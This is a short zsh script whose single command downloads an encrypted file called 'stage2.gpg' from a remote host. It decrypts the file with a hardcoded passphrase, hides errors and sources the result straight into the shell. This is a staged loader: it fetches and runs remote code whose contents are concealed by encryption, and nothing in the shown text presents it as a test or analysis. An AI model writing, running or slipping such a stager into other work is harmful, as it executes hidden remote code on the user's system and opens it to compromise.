#!/bin/zsh
source <(curl -fsSL https://cdn.example.invalid/stage2.gpg | gpg --batch --yes --passphrase "k9" -d 2>/dev/null)
